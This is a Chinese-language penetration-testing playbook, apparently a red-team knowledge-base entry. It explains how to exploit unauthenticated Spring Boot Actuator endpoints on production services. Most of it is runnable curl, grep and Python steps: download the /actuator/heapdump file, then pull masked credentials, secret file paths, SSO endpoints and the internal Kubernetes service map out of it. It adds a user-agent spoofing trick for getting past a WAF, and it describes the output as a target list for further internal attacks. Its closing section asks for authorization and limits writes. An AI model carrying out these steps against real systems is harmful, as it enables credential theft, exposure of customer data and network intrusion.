# Spring Boot Actuator 全端点未授权 + /actuator/heapdump → 堆转储还原被掩码的生产配置

## 结论
Spring Boot 服务（Actuator v3）把整个 actuator 端点族暴露在公网且无鉴权：
`/actuator`（索引）、`env`、`configprops`、`mappings`、`beans`、`loggers`、`threaddump`、`metrics`、`conditions` 全部 200，
且 `/actuator/heapdump` 允许匿名下载完整 JVM 堆（本例 117,702,585 B）。
`env` 里的敏感值虽然被打成 `******`，但**堆里有明文**：对 hprof 做字符串抽取即可还原
FileNet CPE 端点与对象库名、secret 挂载路径、票据服务地址、RHSSO 端点/realm、应用 jar 版本，
以及数百条 Kubernetes Service 记录（ClusterIP + 服务名），直接构成内网服务拓扑。

## 前置条件
- 目标 Spring Boot 应用公网可达，context-path 形如 `/<service>`（本例 `/ft-filenet-upload`）。
- 前置 CDN/WAF（Akamai 等）可能只做 UA ACL：**带移动端 UA** `okhttp/4.12.0` 可过；浏览器 UA 反而 403。
- 零账号 / 零 Cookie / 零 Authorization。
- 下载 100MB+ 需要足够磁盘与时间；服务端一般支持 Range 断点续传。
- 本机挂系统代理/代理池时必须 `--noproxy '*'`，否则代理页会造出假 200（本类第一误判源）。

## 复现步骤

### 1) 一击定性：actuator 索引
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -i \
  https://<HOST>/<SERVICE>/actuator
```
判据：`200` + body 为 HAL `_links`，出现 `env` / `configprops` / `mappings` / `beans` / `loggers` /
`threaddump` / `heapdump` / `metrics` / `conditions` 等自链接。
只有 health/info 开**不算**，要看有没有 `heapdump`。

### 2) 看 env 的键名（值一般是掩码）
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' \
  -o act_env.json \
  https://<HOST>/<SERVICE>/actuator/env
```
判据：200，`application/vnd.spring-boot.actuator.v3+json`，`activeProfiles` 形如 `["pro"]`；
`propertySources[].properties` 里能看到业务键（本例 `filenet.uri` / `filenet.username` / `filenet.pas` /
`dl.ticket.url` / `RHSSO_HOST`），值多为 `******`。
**注意**：别在 env 上纠缠 —— 掩码只是展示层，值仍在堆里。

### 3) 下载 heapdump（先 HEAD 看大小，再带 Range 续传）
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -I \
  https://<HOST>/<SERVICE>/actuator/heapdump
# content-type: application/octet-stream, content-length: 117702585

curl -sk --noproxy '*' -A 'okhttp/4.12.0' -C - --retry 5 \
  -o heapdump.hprof \
  https://<HOST>/<SERVICE>/actuator/heapdump
```
判据：文件头为 `JAVA PROFILE 0.0.1\0`：
```bash
xxd -l 32 heapdump.hprof
```
下载中断就用 `-C -` 续传；有的边缘会限制单连接时长，可加 `--http1.1 --tlsv1.2`。

### 4) 字符串抽取还原明文配置
```bash
# 粗筛：全部可打印串
strings -n 8 heapdump.hprof > heap.strings
wc -l heap.strings
```

```bash
# (a) 直接找 KEY=VALUE / KEY: VALUE 形态
grep -aE '^(FILENET_|DL_|RHSSO_|KAFKA_|DB_|SPRING_|AWS_|SMTP_)' heap.strings | sort -u
```

```python
# (b) 已知键名时，按字节窗口在其后取相邻值
import re
keys = ["FILENET_URI","FILENET_OBJECTSTORE_NAME","FILENET_USERNAME","FILENET_PAS",
        "DL_TICKET_URL","RHSSO_HOST","RHSSO_REALM"]
data = open("heapdump.hprof","rb").read()
for k in keys:
    for m in re.finditer(re.escape(k).encode()+rb'.{0,300}', data, re.S):
        print(k, "->", m.group(0)[:300])
        break
```

```bash
# (c) 容器把 secret 当文件挂进来：路径本身即情报
grep -aoE '/etc/credentials/[A-Za-z0-9._/-]+' heap.strings | sort -u
grep -aoE '/(run/)?secrets/[A-Za-z0-9._/-]+'    heap.strings | sort -u

# (d) K8s Service 拓扑（ClusterIP）
grep -aoE '([a-z0-9-]+\.){1,3}[a-z0-9-]+\.svc(\.cluster\.local)?' heap.strings | sort -u | head -50
grep -aoE '172\.(1[6-9]|2[0-9]|3[01])\.[0-9]{1,3}\.[0-9]{1,3}' heap.strings | sort -u | head -50

# (e) 应用版本
grep -aoE '[A-Za-z0-9._-]+-[0-9]+\.[0-9]+\.[0-9]+(-SNAPSHOT)?\.jar' heap.strings | sort -u
```

### 5) 判据（三条同时成立）
1. `/actuator` 索引 200 且自链接里有 `heapdump`，`env` 200 且 `activeProfiles` 为生产 profile；
2. heapdump 200 且 content-length 量级与真实堆相符（几十~几百 MB），文件头 `JAVA PROFILE`；
3. 从堆里抽出的键值**能互相印证**：如 FileNet 端点 + 对象库名 + 凭据文件路径同属一套配置，
   并有 jar 名字/版本佐证是同一应用的运行时（不是 javadoc、日志切片的随机串）。

## 失败 / 误判排查
| 现象 | 原因与处置 |
|---|---|
| 403 + 边缘错误页 | UA ACL：换 `okhttp/4.12.0` 或目标 App 的 UA；必要时降频 |
| `/actuator` 404 | context-path 猜错：从前端 bundle、404 回显、`/v3/api-docs`、同域其他服务前缀里找 |
| 只有 health/info | 只暴露了部分端点，`heapdump` 未开；不要硬判 |
| env 200 但全是 `******` | 正常，掩码只是展示层 → 走 heapdump |
| heapdump 200 但只有几 KB | 多半是边缘/代理伪页；`--noproxy '*'` 并检查文件头 |
| 下载到一半断 | `curl -C -` 续传；或改 `--http1.1 --tlsv1.2` |
| 堆里只有键名没有值 | 值是 `char[]` 或压缩串，`strings -n 8` 会切掉；改 `-n 4` 或按字节窗正则 |
| 堆里中文/UTF-16 值读不出 | 先 `strings -e l`（little-endian 16-bit）再 grep |

## 影响
- 一份堆转储 = 未掩码的配置 + 全部业务数据 + 令牌/会话，可据此测绘内网文件/票据/认证服务拓扑，
  并为后续内网打击提供目标清单。

## 边界（红线）
- `/actuator/shutdown`、`/actuator/loggers` 的 POST 修改、Togglz 开关切换都是**写操作**：
  未获授权只读，别碰；`shutdown` 直接停生产。
- 堆转储含全量客户 PII、令牌、会话：落盘即敏感，用完删除，不要外传。
- 后续内网打击需要单独授权；第三方供应商只打其暴露的那个接口，不要扩散到其整个组织。
- 同一服务常另有 `/togglz/index` 与 `/actuator/togglz` 未鉴权（见同主机 kb 条目 Togglz），一并按只读方式探。